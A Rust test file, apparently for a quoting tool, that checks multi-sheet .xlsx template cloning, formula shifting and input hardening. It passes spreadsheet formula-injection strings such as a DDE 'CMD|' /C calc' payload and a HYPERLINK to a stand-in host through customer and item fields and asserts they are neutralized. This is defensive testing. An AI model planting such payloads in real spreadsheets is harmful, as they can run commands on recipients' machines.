//! Sprint100 Track C — Real Multi-Sheet `.xlsx` Template Cloning & Formula Auto-Fill Tests.
//! Covers:
//! 1. Mode 2 (`template_sheet_append`): cloning an arbitrary multi-sheet customer inquiry workbook
//!    (`Sheet1` + `产品说明`), preserving all original sheets & styles byte-for-byte while appending
//!    a live-formula worksheet (`自动算价明细` / unique suffix on collision) with formula-injection
//!    neutralization, zero `#REF!`, and verified before==after template SHA-256.
//! 2. Mode 1 (`template_placeholder_fill`): cloning a multi-sheet placeholder template
//!    (`sharedStrings`-backed `{{customer_name}}`, repeating `{{item.name}}` / `{{item.qty}}` /
//!    `{{item.unit_price}}` + `=C7*D7` + `=SUM(E7:E7)` + tax/total formulas below), expanding rows
//!    cleanly, shifting formulas & mergeCells without `#REF!`, preserving cell `s="..."` styles and
//!    keeping Sheet 2 byte-identical.
//! 3. Strict fail-closed security hardening on `template_path`: rejects symlinks, sensitive paths
//!    (`.ssh`/`.weslack`), macOS bundles (`.app`), non-`.xlsx` extensions, XXE `<!DOCTYPE`/`<!ENTITY`,
//!    ZIP entry path traversal (`..`), ZIP-bomb (>50x ratio / >120 entries), corrupt non-ZIP `.xlsx`,
//!    and never clobbers a template residing inside `export_output_dir`.

use serde_json::json;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};
use weslack_core::rpc::dispatch_rpc;
use weslack_core::sales_deliverables::sha256_file_hex;
use weslack_core::storage::HybridStore;

struct TempDirGuard {
    dir: PathBuf,
}

impl TempDirGuard {
    fn new(tag: &str) -> Self {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!(
            "weslack-multisheet-{tag}-{}-{nanos}",
            std::process::id()
        ));
        fs::create_dir_all(&dir).expect("create temp dir");
        Self { dir }
    }
}

impl Drop for TempDirGuard {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

fn find_python3() -> PathBuf {
    for dir in ["/opt/homebrew/bin", "/usr/local/bin", "/usr/bin", "/bin"] {
        let p = Path::new(dir).join("python3");
        if p.is_file() {
            return p;
        }
    }
    if let Ok(path_env) = std::env::var("PATH") {
        for dir in path_env.split(':') {
            let p = Path::new(dir).join("python3");
            if p.is_file() {
                return p;
            }
        }
    }
    panic!("test requires system python3 stdlib");
}

fn crc32_ieee(bytes: &[u8]) -> u32 {
    let mut crc: u32 = 0xFFFF_FFFF;
    for &b in bytes {
        crc ^= u32::from(b);
        for _ in 0..8 {
            if (crc & 1) != 0 {
                crc = (crc >> 1) ^ 0xEDB8_8320;
            } else {
                crc >>= 1;
            }
        }
    }
    !crc
}

fn build_zip_store(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf: Vec<u8> = Vec::new();
    let mut cd: Vec<u8> = Vec::new();
    let dos_time: u16 = 0;
    let dos_date: u16 = 0x5421;

    for &(name, data) in entries {
        let name_b = name.as_bytes();
        let crc = crc32_ieee(data);
        let size = data.len() as u32;
        let name_len = name_b.len() as u16;
        let local_off = buf.len() as u32;

        buf.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&0x0800u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&dos_time.to_le_bytes());
        buf.extend_from_slice(&dos_date.to_le_bytes());
        buf.extend_from_slice(&crc.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
        buf.extend_from_slice(&name_len.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(name_b);
        buf.extend_from_slice(data);

        cd.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&0x0800u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&dos_time.to_le_bytes());
        cd.extend_from_slice(&dos_date.to_le_bytes());
        cd.extend_from_slice(&crc.to_le_bytes());
        cd.extend_from_slice(&size.to_le_bytes());
        cd.extend_from_slice(&size.to_le_bytes());
        cd.extend_from_slice(&name_len.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u32.to_le_bytes());
        cd.extend_from_slice(&local_off.to_le_bytes());
        cd.extend_from_slice(name_b);
    }

    let cd_off = buf.len() as u32;
    let cd_size = cd.len() as u32;
    let count = entries.len() as u16;
    buf.extend_from_slice(&cd);

    buf.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&count.to_le_bytes());
    buf.extend_from_slice(&count.to_le_bytes());
    buf.extend_from_slice(&cd_size.to_le_bytes());
    buf.extend_from_slice(&cd_off.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf
}

fn setup_store(root: &Path) -> (PathBuf, PathBuf, PathBuf) {
    let db_path = root.join("weslack.db");
    let template_dir = root.join("02-template-ro");
    let export_dir = root.join("03-exports");
    fs::create_dir_all(&template_dir).unwrap();
    fs::create_dir_all(&export_dir).unwrap();

    let store = HybridStore::open(&db_path).expect("open store");
    let mut settings = store.load_settings().expect("load settings");
    settings.quote_template_dir = template_dir.to_string_lossy().to_string();
    settings.export_output_dir = export_dir.to_string_lossy().to_string();
    settings.usd_cny_rate = Some(7.25);
    store.save_settings(&settings).expect("save settings");
    drop(store);
    (db_path, template_dir, export_dir)
}

const SAMPLE_STYLES_XML: &str = r##"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <numFmts count="3">
    <numFmt numFmtId="164" formatCode="#,##0.##"/>
    <numFmt numFmtId="165" formatCode="#,##0.00"/>
    <numFmt numFmtId="166" formatCode="0.0%"/>
  </numFmts>
  <fonts count="3">
    <font><sz val="11"/><name val="PingFang SC"/></font>
    <font><b/><sz val="14"/><name val="PingFang SC"/></font>
    <font><b/><sz val="11"/><name val="PingFang SC"/></font>
  </fonts>
  <fills count="4">
    <fill><patternFill patternType="none"/></fill>
    <fill><patternFill patternType="gray125"/></fill>
    <fill><patternFill patternType="solid"><fgColor rgb="FFEEF2F6"/><bgColor indexed="64"/></patternFill></fill>
    <fill><patternFill patternType="solid"><fgColor rgb="FFE6F4EC"/><bgColor indexed="64"/></patternFill></fill>
  </fills>
  <borders count="2">
    <border><left/><right/><top/><bottom/><diagonal/></border>
    <border>
      <left style="thin"><color rgb="FFD0D7DE"/></left>
      <right style="thin"><color rgb="FFD0D7DE"/></right>
      <top style="thin"><color rgb="FFD0D7DE"/></top>
      <bottom style="thin"><color rgb="FFD0D7DE"/></bottom>
      <diagonal/>
    </border>
  </borders>
  <cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs>
  <cellXfs count="8">
    <xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/>
    <xf numFmtId="0" fontId="1" fillId="0" borderId="0" xfId="0" applyFont="1"/>
    <xf numFmtId="0" fontId="2" fillId="2" borderId="1" xfId="0" applyFont="1" applyFill="1" applyBorder="1"/>
    <xf numFmtId="0" fontId="0" fillId="0" borderId="1" xfId="0" applyBorder="1"/>
    <xf numFmtId="164" fontId="0" fillId="0" borderId="1" xfId="0" applyNumberFormat="1" applyBorder="1"/>
    <xf numFmtId="165" fontId="0" fillId="0" borderId="1" xfId="0" applyNumberFormat="1" applyBorder="1"/>
    <xf numFmtId="165" fontId="2" fillId="3" borderId="1" xfId="0" applyNumberFormat="1" applyFont="1" applyFill="1" applyBorder="1"/>
    <xf numFmtId="166" fontId="0" fillId="0" borderId="1" xfId="0" applyNumberFormat="1" applyBorder="1"/>
  </cellXfs>
</styleSheet>"##;

const ROOT_RELS_XML: &str = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>"#;

const PRODUCT_SPEC_SHEET_XML: &str = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1"><c r="A1" s="1" t="inlineStr"><is><t>产品材质与质保说明（原件保留）</t></is></c></row>
    <row r="2"><c r="A2" s="3" t="inlineStr"><is><t>304不锈钢盐雾测试48小时通过</t></is></c><c r="B2"><v>48</v></c></row>
  </sheetData>
</worksheet>"#;

fn build_arbitrary_two_sheet_inquiry_xlsx(sheet1_name: &str) -> Vec<u8> {
    let ct = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  <Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  <Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>
  <Override PartName="/xl/calcChain.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.calcChain+xml"/>
</Types>"#;

    let wb = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>
    <sheet name="{sheet1_name}" sheetId="1" r:id="rId1"/>
    <sheet name="产品说明" sheetId="2" r:id="rId2"/>
  </sheets>
</workbook>"#
    );

    let wb_rels = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  <Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/calcChain" Target="calcChain.xml"/>
</Relationships>"#;

    let sheet1 = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1"><c r="A1" s="1" t="inlineStr"><is><t>客户原始询价清单（严禁覆盖）</t></is></c></row>
    <row r="2"><c r="A2" s="3" t="inlineStr"><is><t>门锁合页A款</t></is></c><c r="B2" s="4"><v>500</v></c></row>
  </sheetData>
</worksheet>"#;

    let calc_chain = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<calcChain xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><c r="B2" i="1"/></calcChain>"#;

    build_zip_store(&[
        ("[Content_Types].xml", ct.as_bytes()),
        ("_rels/.rels", ROOT_RELS_XML.as_bytes()),
        ("xl/workbook.xml", wb.as_bytes()),
        ("xl/_rels/workbook.xml.rels", wb_rels.as_bytes()),
        ("xl/styles.xml", SAMPLE_STYLES_XML.as_bytes()),
        ("xl/worksheets/sheet1.xml", sheet1.as_bytes()),
        ("xl/worksheets/sheet2.xml", PRODUCT_SPEC_SHEET_XML.as_bytes()),
        ("xl/calcChain.xml", calc_chain.as_bytes()),
    ])
}

fn build_placeholder_two_sheet_xlsx() -> Vec<u8> {
    let ct = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  <Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  <Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>
  <Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>
</Types>"#;

    let wb = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>
    <sheet name="标准报价单" sheetId="1" r:id="rId1"/>
    <sheet name="产品说明" sheetId="2" r:id="rId2"/>
  </sheets>
</workbook>"#;

    let wb_rels = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  <Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>
</Relationships>"#;

    // Shared strings: 0 = {{customer_name}}, 1 = {{item.name}}, 2 = {{item.qty}}, 3 = {{item.unit_price}}, 4 = {{item.note}}, 5 = {{item.index}}
    let shared_strings = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="6" uniqueCount="6">
  <si><t>{{customer_name}}</t></si>
  <si><t>{{item.name}}</t></si>
  <si><t>{{item.qty}}</t></si>
  <si><t>{{item.unit_price}}</t></si>
  <si><t>{{item.note}}</t></si>
  <si><t>{{item.index}}</t></si>
</sst>"#;

    let sheet1 = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <dimension ref="A1:F10"/>
  <sheetData>
    <row r="1"><c r="A1" s="1" t="inlineStr"><is><t>{{quote_title}}</t></is></c></row>
    <row r="2">
      <c r="A2" s="2" t="inlineStr"><is><t>客户</t></is></c>
      <c r="B2" s="3" t="s"><v>0</v></c>
      <c r="C2" s="2" t="inlineStr"><is><t>日期</t></is></c>
      <c r="D2" s="3" t="inlineStr"><is><t>{{date}}</t></is></c>
    </row>
    <row r="4">
      <c r="A4" s="2" t="inlineStr"><is><t>税率</t></is></c>
      <c r="B4" s="7" t="inlineStr"><is><t>{{tax_rate}}</t></is></c>
    </row>
    <row r="6">
      <c r="A6" s="2" t="inlineStr"><is><t>序号</t></is></c>
      <c r="B6" s="2" t="inlineStr"><is><t>品名</t></is></c>
      <c r="C6" s="2" t="inlineStr"><is><t>数量</t></is></c>
      <c r="D6" s="2" t="inlineStr"><is><t>单价</t></is></c>
      <c r="E6" s="2" t="inlineStr"><is><t>金额</t></is></c>
      <c r="F6" s="2" t="inlineStr"><is><t>备注</t></is></c>
    </row>
    <row r="7">
      <c r="A7" s="4" t="s"><v>5</v></c>
      <c r="B7" s="3" t="s"><v>1</v></c>
      <c r="C7" s="4" t="s"><v>2</v></c>
      <c r="D7" s="5" t="s"><v>3</v></c>
      <c r="E7" s="5"><f>C7*D7</f><v>0</v></c>
      <c r="F7" s="3" t="s"><v>4</v></c>
    </row>
    <row r="8">
      <c r="D8" s="2" t="inlineStr"><is><t>小计</t></is></c>
      <c r="E8" s="5"><f>SUM(E7:E7)</f><v>0</v></c>
    </row>
    <row r="9">
      <c r="D9" s="2" t="inlineStr"><is><t>税额</t></is></c>
      <c r="E9" s="5"><f>E8*$B$4</f><v>0</v></c>
    </row>
    <row r="10">
      <c r="A10" s="3" t="inlineStr"><is><t>条款：{{notes}}</t></is></c>
      <c r="D10" s="6" t="inlineStr"><is><t>总计</t></is></c>
      <c r="E10" s="6"><f>E8+E9</f><v>0</v></c>
      <c r="F10" s="3"><f>'产品说明'!B2</f><v>48</v></c>
    </row>
  </sheetData>
  <mergeCells count="1"><mergeCell ref="A10:C10"/></mergeCells>
</worksheet>"#;

    build_zip_store(&[
        ("[Content_Types].xml", ct.as_bytes()),
        ("_rels/.rels", ROOT_RELS_XML.as_bytes()),
        ("xl/workbook.xml", wb.as_bytes()),
        ("xl/_rels/workbook.xml.rels", wb_rels.as_bytes()),
        ("xl/styles.xml", SAMPLE_STYLES_XML.as_bytes()),
        ("xl/sharedStrings.xml", shared_strings.as_bytes()),
        ("xl/worksheets/sheet1.xml", sheet1.as_bytes()),
        ("xl/worksheets/sheet2.xml", PRODUCT_SPEC_SHEET_XML.as_bytes()),
    ])
}

#[test]
fn multisheet_arbitrary_inquiry_workbook_appends_live_formula_sheet_and_preserves_originals_byte_intact(
) {
    let py = find_python3();
    let tmp = TempDirGuard::new("append");
    let (db_path, template_dir, export_dir) = setup_store(&tmp.dir);
    let canon_export = fs::canonicalize(&export_dir).unwrap();

    // Place real 2-sheet arbitrary inquiry workbook in read-only quote_template_dir (auto-discovered!)
    let tpl_path = template_dir.join("客户多表询价单.xlsx");
    let tpl_bytes = build_arbitrary_two_sheet_inquiry_xlsx("Sheet1");
    fs::write(&tpl_path, &tpl_bytes).unwrap();
    let sha_before = sha256_file_hex(&tpl_path).unwrap();

    let resp = dispatch_rpc(
        &db_path,
        "export_formula_quote_xlsx",
        &json!({
            "customer_name": "=CMD|' /C calc'!A0 北美五金\u{202E}\u{FFFE}",
            "currency": "CNY",
            "tax_rate_percent": 13,
            "notes": "+1+2 交期7天",
            "items": [
                { "name": "=HYPERLINK(\"http://evil.invalid\") 304铰链", "qty": 500, "unit_price": 18.5, "note": "@SUM(1,2) 刻字" },
                { "name": "-2+3 彩盒包装", "qty": 200, "unit_price": 4.25 }
            ]
        }),
    );
    assert_eq!(resp["ok"], json!(true), "append mode failed: {resp}");
    let data = &resp["data"];
    assert_eq!(data["template_mode"], json!("template_sheet_append"));
    assert_eq!(data["preserved_sheet_count"], json!(3));
    assert_eq!(data["template_untouched"], json!(true));
    assert_eq!(data["converted_currency"], json!("USD"));
    assert!(data["formula_count"].as_u64().unwrap_or(0) >= 6);

    let out_path = PathBuf::from(data["output_path"].as_str().unwrap());
    assert!(out_path.is_file() && out_path.starts_with(&canon_export));
    assert_eq!(
        sha256_file_hex(&tpl_path).unwrap(),
        sha_before,
        "original multi-sheet template MUST remain byte-for-byte identical"
    );

    // Inspect output ZIP with isolated python3 stdlib: original sheets & styles byte-intact + new sheet formulas!
    let check_script = r##"
import sys, zipfile, xml.etree.ElementTree as ET

orig_path, out_path = sys.argv[1], sys.argv[2]
M = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
PR = "http://schemas.openxmlformats.org/package/2006/relationships"
CT = "http://schemas.openxmlformats.org/package/2006/content-types"

with zipfile.ZipFile(orig_path, "r") as oz, zipfile.ZipFile(out_path, "r") as nz:
    assert nz.testzip() is None, "CRC check failed"
    assert "xl/calcChain.xml" not in nz.namelist(), "stale calcChain must be stripped"
    for p in ("xl/worksheets/sheet1.xml", "xl/worksheets/sheet2.xml", "xl/styles.xml"):
        assert nz.read(p) == oz.read(p), f"{p} was NOT preserved byte-intact!"

    wb = ET.fromstring(nz.read("xl/workbook.xml"))
    sheets = wb.findall(f".//{{{M}}}sheet")
    names = [s.attrib["name"] for s in sheets]
    assert names == ["Sheet1", "产品说明", "自动算价明细"], f"unexpected sheets: {names}"
    calc_pr = wb.find(f"{{{M}}}calcPr")
    assert calc_pr is not None and calc_pr.attrib.get("fullCalcOnLoad") == "1"

    wb_rels = ET.fromstring(nz.read("xl/_rels/workbook.xml.rels"))
    rel_targets = {r.attrib["Id"]: r.attrib["Target"] for r in wb_rels.findall(f"{{{PR}}}Relationship")}
    new_rid = sheets[2].attrib[f"{{{R}}}id"]
    assert rel_targets[new_rid] == "worksheets/sheet3.xml"

    ct = ET.fromstring(nz.read("[Content_Types].xml"))
    overrides = {o.attrib["PartName"] for o in ct.findall(f"{{{CT}}}Override")}
    assert "/xl/worksheets/sheet3.xml" in overrides
    assert "/xl/calcChain.xml" not in overrides

    s3_xml = nz.read("xl/worksheets/sheet3.xml").decode("utf-8")
    assert "#REF!" not in s3_xml and "#VALUE!" not in s3_xml
    assert "\u202e" not in s3_xml and "\ufffe" not in s3_xml
    s3 = ET.fromstring(s3_xml.encode("utf-8"))
    formulas = {c.attrib["r"]: c.find(f"{{{M}}}f").text for c in s3.findall(f".//{{{M}}}c") if c.find(f"{{{M}}}f") is not None}
    assert formulas["E7"] == "C7*D7", formulas
    assert formulas["E8"] == "C8*D8", formulas
    assert formulas["E9"] == "SUM(E7:E8)", formulas
    assert formulas["E10"] == "E9*$B$4", formulas
    assert formulas["E11"] == "E9+E10", formulas
    assert formulas["E12"] == "E11/$D$3", formulas

    texts = {c.attrib["r"]: "".join(t.text or "" for t in c.findall(f".//{{{M}}}t")) for c in s3.findall(f".//{{{M}}}c") if c.attrib.get("t") == "inlineStr"}
    assert texts["B2"].startswith("'=CMD|"), texts["B2"]
    assert texts["B7"].startswith("'=HYPERLINK("), texts["B7"]
    assert texts["F7"].startswith("'@SUM(1,2)"), texts["F7"]
    assert texts["B8"].startswith("'-2+3"), texts["B8"]
    assert texts["B14"].startswith("'+1+2"), texts["B14"]
"##;
    let status = Command::new(&py)
        .args([
            "-I",
            "-c",
            check_script,
            &tpl_path.to_string_lossy(),
            &out_path.to_string_lossy(),
        ])
        .output()
        .expect("run python check");
    assert!(
        status.status.success(),
        "append output validation failed: {}",
        String::from_utf8_lossy(&status.stderr)
    );

    // Also verify unique sheet name when original template already contains a sheet named `自动算价明细`
    let collide_tpl = tmp.dir.join("已有明细表模板.xlsx");
    fs::write(
        &collide_tpl,
        build_arbitrary_two_sheet_inquiry_xlsx("自动算价明细"),
    )
    .unwrap();
    let col_sha_before = sha256_file_hex(&collide_tpl).unwrap();
    let col_resp = dispatch_rpc(
        &db_path,
        "export_formula_quote_xlsx",
        &json!({
            "customer_name": "测试冲突客户",
            "template_path": collide_tpl.to_string_lossy(),
            "items": [{ "name": "零件A", "qty": 10, "unit_price": 20 }]
        }),
    );
    assert_eq!(col_resp["ok"], json!(true), "collision template failed: {col_resp}");
    assert_eq!(col_resp["data"]["preserved_sheet_count"], json!(3));
    assert_eq!(sha256_file_hex(&collide_tpl).unwrap(), col_sha_before);
    let col_out = col_resp["data"]["output_path"].as_str().unwrap();
    let col_check = Command::new(&py)
        .args([
            "-I",
            "-c",
            "import sys, zipfile, xml.etree.ElementTree as ET
M = 'http://schemas.openxmlformats.org/spreadsheetml/2006/main'
with zipfile.ZipFile(sys.argv[1], 'r') as zf:
    wb = ET.fromstring(zf.read('xl/workbook.xml'))
    names = [s.attrib['name'] for s in wb.findall(f'.//{{{M}}}sheet')]
    assert names == ['自动算价明细', '产品说明', '自动算价明细_2'], f'bad names: {names}'
",
            col_out,
        ])
        .output()
        .expect("check unique sheet name");
    assert!(
        col_check.status.success(),
        "unique sheet name check failed: {}",
        String::from_utf8_lossy(&col_check.stderr)
    );
}

#[test]
fn multisheet_placeholder_template_expands_rows_shifts_formulas_preserves_styles_and_sheet2() {
    let py = find_python3();
    let tmp = TempDirGuard::new("placeholder");
    let (db_path, _template_dir, export_dir) = setup_store(&tmp.dir);
    let canon_export = fs::canonicalize(&export_dir).unwrap();

    let tpl_path = tmp.dir.join("公司多表占位模板.xlsx");
    fs::write(&tpl_path, build_placeholder_two_sheet_xlsx()).unwrap();
    let sha_before = sha256_file_hex(&tpl_path).unwrap();

    let resp = dispatch_rpc(
        &db_path,
        "export_formula_quote_xlsx",
        &json!({
            "customer_name": "=EVIL() 华东机电-李总",
            "quote_title": "2026年度定制报价单",
            "currency": "CNY",
            "tax_rate_percent": 13,
            "notes": "款到7个工作日发货",
            "template_path": tpl_path.to_string_lossy(),
            "items": [
                { "name": "=CMD|' /C calc'!A0 伺服电机", "qty": 10, "unit_price": 1200, "note": "带编码器" },
                { "name": "精密减速机", "qty": 10, "unit_price": 850, "note": "10:1" },
                { "name": "配套电缆", "qty": 20, "unit_price": 75 }
            ]
        }),
    );
    assert_eq!(resp["ok"], json!(true), "placeholder mode failed: {resp}");
    let data = &resp["data"];
    assert_eq!(data["template_mode"], json!("template_placeholder_fill"));
    assert_eq!(data["preserved_sheet_count"], json!(2));
    assert_eq!(data["template_untouched"], json!(true));
    assert_eq!(data["subtotal"], json!(22000.0));
    assert_eq!(data["tax_amount"], json!(2860.0));
    assert_eq!(data["grand_total"], json!(24860.0));
    assert!(data["formula_count"].as_u64().unwrap_or(0) >= 6);

    let out_path = PathBuf::from(data["output_path"].as_str().unwrap());
    assert!(out_path.is_file() && out_path.starts_with(&canon_export));
    assert_eq!(
        sha256_file_hex(&tpl_path).unwrap(),
        sha_before,
        "placeholder template MUST remain byte-for-byte untouched"
    );

    let check_script = r##"
import sys, zipfile, xml.etree.ElementTree as ET

orig_path, out_path = sys.argv[1], sys.argv[2]
M = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"

with zipfile.ZipFile(orig_path, "r") as oz, zipfile.ZipFile(out_path, "r") as nz:
    assert nz.testzip() is None
    # Sheet 2, styles, and sharedStrings MUST remain byte-for-byte untouched!
    for p in ("xl/worksheets/sheet2.xml", "xl/styles.xml", "xl/sharedStrings.xml"):
        assert nz.read(p) == oz.read(p), f"{p} mutated unexpectedly!"

    wb = ET.fromstring(nz.read("xl/workbook.xml"))
    names = [s.attrib["name"] for s in wb.findall(f".//{{{M}}}sheet")]
    assert names == ["标准报价单", "产品说明"], names

    s1_raw = nz.read("xl/worksheets/sheet1.xml").decode("utf-8")
    assert "#REF!" not in s1_raw and "#VALUE!" not in s1_raw
    assert "{{customer_name}}" not in s1_raw and "{{item.name}}" not in s1_raw
    s1 = ET.fromstring(s1_raw.encode("utf-8"))

    cells = {c.attrib["r"]: c for c in s1.findall(f".//{{{M}}}c")}
    # Customer cell from sharedStrings resolved, neutralized, and style s="3" preserved
    b2 = cells["B2"]
    assert b2.attrib.get("s") == "3", b2.attrib
    b2_text = "".join(t.text or "" for t in b2.findall(f".//{{{M}}}t"))
    assert b2_text.startswith("'=EVIL()"), b2_text

    # Repeating rows 7, 8, 9 with preserved style s="..." & neutralized item 1 name & live formulas
    assert cells["B7"].attrib.get("s") == "3"
    assert "".join(t.text or "" for t in cells["B7"].findall(f".//{{{M}}}t")).startswith("'=CMD|")
    assert cells["C7"].attrib.get("s") == "4"
    assert cells["D7"].attrib.get("s") == "5"
    assert cells["E7"].attrib.get("s") == "5"
    assert cells["E7"].find(f"{{{M}}}f").text == "C7*D7"
    assert cells["E8"].find(f"{{{M}}}f").text == "C8*D8"
    assert cells["E9"].find(f"{{{M}}}f").text == "C9*D9"
    assert cells["E8"].attrib.get("s") == "5"
    assert cells["E9"].attrib.get("s") == "5"

    # Shifted summary rows (8->10, 9->11, 10->12)
    assert cells["E10"].find(f"{{{M}}}f").text == "SUM(E7:E9)", cells["E10"].find(f"{{{M}}}f").text
    assert cells["E11"].find(f"{{{M}}}f").text == "E10*$B$4", cells["E11"].find(f"{{{M}}}f").text
    assert cells["E12"].find(f"{{{M}}}f").text == "E10+E11", cells["E12"].find(f"{{{M}}}f").text
    assert cells["E12"].attrib.get("s") == "6"
    # Cross-sheet formula on shifted row 12 MUST NOT shift the other sheet's row ref!
    assert cells["F12"].find(f"{{{M}}}f").text == "'产品说明'!B2"

    # MergeCell shifted from A10:C10 -> A12:C12
    mcs = [m.attrib["ref"] for m in s1.findall(f".//{{{M}}}mergeCell")]
    assert mcs == ["A12:C12"], mcs
"##;
    let status = Command::new(&py)
        .args([
            "-I",
            "-c",
            check_script,
            &tpl_path.to_string_lossy(),
            &out_path.to_string_lossy(),
        ])
        .output()
        .expect("run placeholder verification");
    assert!(
        status.status.success(),
        "placeholder verification failed: {}",
        String::from_utf8_lossy(&status.stderr)
    );
}

#[test]
fn explicit_template_security_rejects_symlink_sensitive_bundle_xxe_zipbomb_traversal_and_corrupt() {
    let py = find_python3();
    let tmp = TempDirGuard::new("security");
    let (db_path, _template_dir, export_dir) = setup_store(&tmp.dir);

    let valid_tpl = tmp.dir.join("valid.xlsx");
    fs::write(&valid_tpl, build_arbitrary_two_sheet_inquiry_xlsx("Sheet1")).unwrap();

    let call_with_tpl = |tpl: &Path| {
        dispatch_rpc(
            &db_path,
            "export_formula_quote_xlsx",
            &json!({
                "customer_name": "安全测试客户",
                "template_path": tpl.to_string_lossy(),
                "items": [{ "name": "零件", "qty": 2, "unit_price": 50 }]
            }),
